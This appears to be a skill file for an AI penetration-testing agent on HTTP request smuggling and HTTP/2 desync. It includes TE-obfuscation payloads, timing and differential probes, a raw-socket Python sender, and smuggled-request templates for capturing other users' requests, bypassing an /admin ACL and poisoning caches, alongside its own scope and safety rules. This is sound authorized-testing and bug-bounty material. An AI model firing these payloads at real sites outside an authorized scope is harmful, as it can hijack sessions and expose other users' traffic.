---
name: http2_desync
description: HTTP/2 desync and request smuggling — H2.CL and H2.TE downgrades, header injection through HTTP/2, client-side and pause-based desync, safe detection and proof
---

# HTTP Request Smuggling & Desync

> Smuggling is a parser differential: front-end and back-end disagree about where
> one request ends, and an attacker's "second" request rides inside the next
> victim's. Desync is the modern framing — CL.TE vs TE.CL is only the entry point.

## The two length headers

| Header | Who honors it |
|---|---|
| `Content-Length: N` | most clients, simple stacks |
| `Transfer-Encoding: chunked` | proxies, HTTP/1.1 stacks |

A request with both is ambiguous; the differential between what the front-end
does and what the back-end does is the exploit.

## Classic classes

| Class | Front-end | Back-end | Effect |
|---|---|---|---|
| CL.TE | trusts `Content-Length` | trusts `Transfer-Encoding` | smuggled prefix after the body |
| TE.CL | trusts `Transfer-Encoding` | trusts `Content-Length` | smuggled suffix |
| TE.TE | both accept TE, but one is obfuscated | — | which side normalizes decides |

### TE obfuscations for TE.TE

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked          (space before colon)
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: x\r\nTransfer-Encoding: chunked
Transfer-Encoding
: chunked
```

## Detection — safe probes first

A timing probe is the gentlest signal:

```python
# CL.TE: back-end waits for the chunked terminator that never comes
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked

1
Z
```

If that request hangs then times out, the back-end honored TE (CL.TE desync).
Mirror it for TE.CL: send a `Content-Length` longer than the body and time the
response.

Then differential probes:

```
POST / HTTP/1.1
Host: target
Content-Length: 40
Transfer-Encoding: chunked

0

GET /404check HTTP/1.1
Host: target
X: x
```

A subsequent request to `/` returning the `/404check` response is confirmation.

## Exploitation patterns

| Goal | Smuggled request |
|---|---|
| capture other users' requests | `POST /collect` with a huge `Content-Length`; victim's request lands in your body |
| bypass front-end controls | `GET /admin` where the front-end ACL blocks `/admin` |
| poison the cache | smuggled request caches attacker content under a real URL |
| steal headers | reflect the victim's `Cookie` via an app feature that echoes a header |
| response queue poisoning | smuggle a partial request; victim receives *your* response |

### Capturing victim requests

```
POST /comment HTTP/1.1
Host: target
Content-Length: 500

Comment: next-request-will-land-here
```

The next real user's request appears as the comment body. This is the strongest
demonstration — their session cookie in *your* stored content.

### Auth bypass via front-end ACL

Front-end blocks `/admin` by path; back-end never sees the same path:

```
GET / HTTP/1.1
Host: target
Content-Length: 60

GET /admin HTTP/1.1
Host: target
X-Ignore: x
```

## HTTP/2-specific desync

H2→H1 conversion is where modern smuggling lives. The `:path`, `:authority`
pseudo-headers and header-name injection into the H1 request line:

| Vector | Payload shape |
|---|---|
| `:path` override | h2 `:path: /` + `path: /admin` (duplicate, different normalization) |
| CRLF in headers | h2 header values may contain `\r\n` when the front-end validates loosely |
| `Content-Length` mismatch | h2 frame with both CL and TE; conversion emits both |
| `upgrade`/`connect` misuse | protocol conversion quirks |

Tooling: `h2c` smuggling, and `h2` support in recent `smuggler.py`.

## Client-side desync (CSD)

No front-end needed: a browser connects to the origin directly, and the *app's*
response framing desyncs the socket. CL.0 class — the back-end ignores
`Content-Length` on some resource types.

Test: browser sends `POST /` with a `Content-Length` body containing a smuggled
request; the *next* navigation is answered by the smuggled request. Used for
stored XSS on pages without reflection, and for response-queue poisoning against
other site users on the same connection.

## Tooling

```bash
# smuggler (preinstalled, /opt/smuggler) — CL.TE / TE.CL timing detection with many TE mutations
smuggler -u https://target/ -t 10
```

`curl` and `requests` normalise framing, so send ambiguous HTTP/1.1 requests
over a raw TLS socket:

```python
import socket, ssl, time
def raw(host, data: bytes, port=443, timeout=12):
    s = ssl.create_default_context().wrap_socket(socket.create_connection((host, port), timeout=timeout), server_hostname=host)
    t = time.time(); s.sendall(data); out = b""
    try:
        while chunk := s.recv(65536): out += chunk
    except socket.timeout: pass
    return round(time.time() - t, 1), out[:300]
req = (b"POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 4\r\n"
       b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n1\r\nZ\r\nQ")
print(raw("target.com", req))     # ~timeout vs a fast control without TE = CL.TE candidate
```

HTTP/2 downgrade probes (H2.CL, H2.TE, CRLF in header values) need frames
that HTTP/2 clients refuse to build: use the `h2` library (in the venv,
`/app/.venv/bin/python`) with `h2.config.H2Configuration(validate_outbound_headers=False, normalize_outbound_headers=False)`
so it sends `content-length` that disagrees with the DATA frame, or
`transfer-encoding: chunked`. There is no h2c smuggler in the sandbox; test
h2c by sending `Upgrade: h2c` + `HTTP2-Settings` through the proxy and checking
for `101 Switching Protocols`.

**Confirm on your own traffic only.** For the differential, send the attack and
your own follow-up on the same connection (or back-to-back within a second),
and use a smuggled prefix that only changes *your* next response (`GET /404-baz-<token>`).
Never use the request-capture pattern against real users: if capture is the
impact, describe it, or capture your own second account's request.

## Proof standard

| Claim | Evidence |
|---|---|
| desync exists | timing probe + a differential that changed the *next* request's response |
| request capture | a victim request's headers in stored content (redact cookies in the report) |
| ACL bypass | blocked path returning 200 through the smuggle |
| response queue poisoning | a user fetch receiving your response |

Timing alone is **not** a finding. The differential is.

## Safety

Smuggling interferes with *other users'* traffic. Detect minimally, demonstrate
once, and stop — a live desync on a production front-end degrades everyone
behind it. Prefer short, single-shot proofs and record timing immediately after.

## Anti-patterns

- Reporting from a timeout without a differential
- Leaving a desynced connection poisoning real users while you write up
- Assuming HTTP/2 ⇒ no smuggling (the opposite is true on conversion edges)
- Capturing and keeping other users' cookies beyond the proof

## Real-world patterns

`search_disclosed_reports(query="http/2 <issue>")`, `query="h2c smuggling"`:

- HackerOne #493176 — partial report-content leakage via HTTP/2 concurrent stream handling ($2,500).
- Apache Tomcat CVE-2024-34750 (Internet Bug Bounty #2586226) — HTTP/2 connector DoS ($4,920).
- curl #3630310, #3335085 — HTTP/2 push and connection-reuse issues (client-side; relevant when the target's backend is the client).

## Triage reality

- Desync proven with a self-contained differential = high; capturing other users' responses = critical. Crash-only HTTP/2 DoS is usually out of scope on bug-bounty programs (in scope for IBB/open-source).


## Tells from disclosed reports
- **H2 to H1 downgrade desync paid** (Basecamp $7.5k, #919175): authenticated POST with `transfer-encoding: chunked` plus a second TE value, smuggled `GET` with `X-Forwarded-Host` and `X-Forwarded-Proto: http` to get an off-site redirect cached. Check whether a bare `transfer-encoding` or `content-length` header survives the downgrade, then use a header-injection gadget for impact.
- **Proxy config fields that emit headers** (Cloudflare transform rules and Origin Rules `host_header`, $6000 and $3100) can inject `Transfer-Encoding` or a different Host into the upstream request; these are desync sources even when the visible client protocol is H2.
- **Spaces in `:method` become request-line injection.** A front end that accepted an H2 `:method` containing spaces wrote it straight into the HTTP/1.1 request line on downgrade, so the back end saw extra path and version tokens (Apache #1391549). Send `:method` values like `GET /x HTTP/1.1` and watch for a second parsed request or an altered path.
- **HTTP/2 DoS is IBB-only money.** Tomcat HTTP/2 connector issues (CVE-2024-34750, $4,920) paid through Internet Bug Bounty; the same on a normal program is usually out of scope.
